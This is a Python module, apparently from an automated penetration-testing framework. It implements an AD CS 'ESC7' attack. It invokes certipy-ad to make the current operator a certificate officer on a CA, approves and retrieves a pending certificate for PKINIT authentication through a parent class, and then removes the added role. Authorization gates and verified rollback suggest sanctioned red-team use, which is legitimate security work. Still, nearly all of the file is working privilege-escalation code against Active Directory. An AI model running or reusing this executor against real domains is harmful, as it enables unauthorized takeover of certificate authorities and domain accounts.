"""ESC7 ManageCA self-assignment followed by pending request approval.

This variant changes one CA role for the current operator, uses the existing
pending request path, then removes only that newly added role. CA ACL reads
bind to the selected CA and account; an ambiguous read prevents the write.
"""

from __future__ import annotations

import re

from ..recommend import values
from .adcs_esc7_pending import ADCSESC7PendingExecutor
from .base import StepRecord, redact_argv


def _ca_role_members(output: str, ca: str, role: str) -> set[str] | None:
    """Extract one role from Certipy's CA block, including wrapped members."""
    lines = output.splitlines()
    starts = [
        index
        for index, line in enumerate(lines)
        if (match := re.match(r"^\s*CA Name\s*:\s*(.+?)\s*$", line))
        and match.group(1).casefold() == ca.casefold()
    ]
    if len(starts) != 1:
        return None
    start = starts[0]
    end = next(
        (
            index
            for index in range(start + 1, len(lines))
            if re.match(r"^\s*CA Name\s*:", lines[index]) or lines[index] == "Certificate Templates"
        ),
        len(lines),
    )
    block = lines[start:end]
    found = [
        index
        for index, line in enumerate(block)
        if re.match(rf"^\s*{re.escape(role)}\s*:\s*", line, re.I)
    ]
    if len(found) != 1:
        return None
    first = block[found[0]]
    indent = len(first) - len(first.lstrip())
    members = {first.split(":", 1)[1].strip()}
    for line in block[found[0] + 1 :]:
        if not line.strip():
            break
        next_indent = len(line) - len(line.lstrip())
        if next_indent <= indent or ":" in line:
            break
        members.add(line.strip())
    return {member for member in members if member}


def _has_direct_member(members: set[str], sam: str) -> bool:
    return any(member.rsplit("\\", 1)[-1].casefold() == sam.casefold() for member in members)


class ADCSESC7OfficerExecutor(ADCSESC7PendingExecutor):
    """ManageCA -> own officer role -> approved certificate -> verified revert."""

    technique = "ADCS-ESC7-OFFICER"
    verified_recipe = True  # CLI certificate use and role cleanup verified
    recipe_ref = (
        "CA ACL baseline -> add own officer role -> independent CA ACL readback "
        "-> pending request/issue/retrieve/PKINIT -> remove role and verify absence"
    )

    @staticmethod
    def _officer(cfg) -> str:
        return (cfg.username or "").rsplit("\\", 1)[-1].split("@", 1)[0]

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"certipy-ad find -stdout (CA ACL baseline for {v['ca']})",
            f"certipy-ad ca -ca {v['ca']} -add-officer <current operator>",
            f"certipy-ad find -stdout (confirm officer on {v['ca']})",
            *super().steps_preview(ctx, finding, params),
            "ROLLBACK: remove only this run's officer role and read back absence",
        ]

    def _read_ca_role(
        self, ctx, ca, ldap_scheme, role="ManageCertificates", steps=None, step_name="ca_acl_read"
    ):
        cfg = ctx.config
        argv = [
            "certipy-ad",
            "find",
            *self._op_auth_argv(cfg),
            "-dc-ip",
            cfg.dc_ip,
            "-target",
            cfg.dc_ip,
            "-stdout",
        ]
        if ldap_scheme:
            argv += ["-ldap-scheme", ldap_scheme]
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s)
        output = (res.stdout or "") + (res.stderr or "")
        members = _ca_role_members(output, ca, role) if res.returncode == 0 else None
        if steps is not None:
            steps.append(
                StepRecord(
                    name=step_name,
                    ok=members is not None,
                    argv_display=redact_argv(argv),
                    returncode=res.returncode,
                )
            )
        return members

    def execute(self, ctx, finding, params):
        cfg, v = ctx.config, values(params)
        ca, ca_host = v["ca"], v["ca_host"]
        officer = self._officer(cfg)
        prefix = []
        gate = {"classifier": "not_required", "op": None}
        mutation = {
            "applied": False,
            "rollback": {"performed": False, "verified": False, "method": None},
        }

        def failed(error):
            return self._artifact(prefix, gate, mutation, None, False, [error])

        if not officer:
            return failed("officer_identity_unavailable")
        before = self._read_ca_role(
            ctx, ca, v.get("ldap_scheme"), steps=prefix, step_name="ca_acl_baseline"
        )
        if before is None:
            return failed("ca_acl_baseline_unavailable")
        if _has_direct_member(before, officer):
            return failed("officer_already_present_use_pending_route")

        verdict = ctx.authorizer.authorize("adcs_ca_manage_write", {"ca": ca, "officer": officer})
        if verdict == "denied":
            gate.update(classifier="denied", op="adcs_ca_manage_write")
            return failed("gate_denied:adcs_ca_manage_write")
        if verdict == "approved":
            gate.update(classifier="approved", op="adcs_ca_manage_write")

        ctx._pending_teardown = {
            "ca": ca,
            "ca_host": ca_host,
            "officer": officer,
            "ldap_scheme": v.get("ldap_scheme"),
        }
        mutation["applied"] = True  # side effect possible from the next command
        argv = [
            "certipy-ad",
            "ca",
            *self._op_auth_argv(cfg),
            "-dc-ip",
            cfg.dc_ip,
            "-ca",
            ca,
            "-target",
            ca_host,
            "-add-officer",
            officer,
        ]
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s)
        output = (res.stdout or "") + (res.stderr or "")
        added = bool(
            res.returncode == 0
            and re.search(
                rf"Successfully added officer ['\"]{re.escape(officer)}['\"] on ['\"]{re.escape(ca)}['\"]",
                output,
                re.I,
            )
        )
        prefix.append(
            StepRecord(
                name="add_ca_officer",
                ok=added,
                argv_display=redact_argv(argv),
                returncode=res.returncode,
            )
        )
        if not added:
            return failed("add_officer_unconfirmed")
        after = self._read_ca_role(
            ctx, ca, v.get("ldap_scheme"), steps=prefix, step_name="confirm_ca_officer"
        )
        if after is None or not _has_direct_member(after, officer):
            return failed("officer_readback_unconfirmed")

        artifact = super().execute(ctx, finding, params)
        artifact["steps"] = [step.as_step() for step in prefix] + artifact.get("steps", [])
        terminal = artifact.get("terminal_fact")
        if terminal:
            terminal["predicate"] = (
                f"temporarily assigned certificate officer on {ca}; "
                + terminal.get("predicate", "")
            )
            terminal["officer_assigned"] = True
        return artifact

    def _remove_officer(self, ctx, obligation, steps=None):
        cfg = ctx.config
        ca, officer = obligation["ca"], obligation["officer"]
        scheme = obligation.get("ldap_scheme")
        before = self._read_ca_role(
            ctx, ca, scheme, steps=steps, step_name="officer_cleanup_baseline"
        )
        if before is not None and not _has_direct_member(before, officer):
            return True
        argv = [
            "certipy-ad",
            "ca",
            *self._op_auth_argv(cfg),
            "-dc-ip",
            cfg.dc_ip,
            "-ca",
            ca,
            "-target",
            obligation["ca_host"],
            "-remove-officer",
            officer,
        ]
        res = ctx.runner.run(argv, timeout=cfg.tool_timeout_s)
        if steps is not None:
            steps.append(
                StepRecord(
                    name="remove_ca_officer",
                    ok=res.returncode == 0,
                    argv_display=redact_argv(argv),
                    returncode=res.returncode,
                )
            )
        after = self._read_ca_role(
            ctx, ca, scheme, steps=steps, step_name="confirm_officer_removed"
        )
        return after is not None and not _has_direct_member(after, officer)

    def _rollback(self, ctx, mutation, steps, errors):
        super()._rollback(ctx, mutation, steps, errors)
        if (
            ctx.authorizer.authorize("rollback", {"ca": ctx._pending_teardown.get("ca")})
            == "denied"
        ):
            errors.append("gate_denied:rollback")
            return
        role_ok = self._remove_officer(ctx, ctx._pending_teardown, steps)
        mutation["rollback"]["method"] = (
            "destroy pending key, certificate, and ticket; remove added officer "
            "and read back CA ACL"
        )
        mutation["rollback"]["verified"] = bool(mutation["rollback"]["verified"] and role_ok)
        if not role_ok:
            errors.append("officer_rollback_unverified")

    def teardown(self, ctx, obligation):
        if ctx.authorizer.authorize("rollback", {"ca": obligation.get("ca")}) == "denied":
            return {"performed": False, "verified": False, "method": None}
        key_ok = True
        if obligation.get("run_dir"):
            key_ok = super().teardown(ctx, obligation)["verified"]
        role_ok = self._remove_officer(ctx, obligation)
        return {
            "performed": True,
            "verified": bool(key_ok and role_ok),
            "method": "destroy key material, remove added officer, and verify CA ACL",
        }
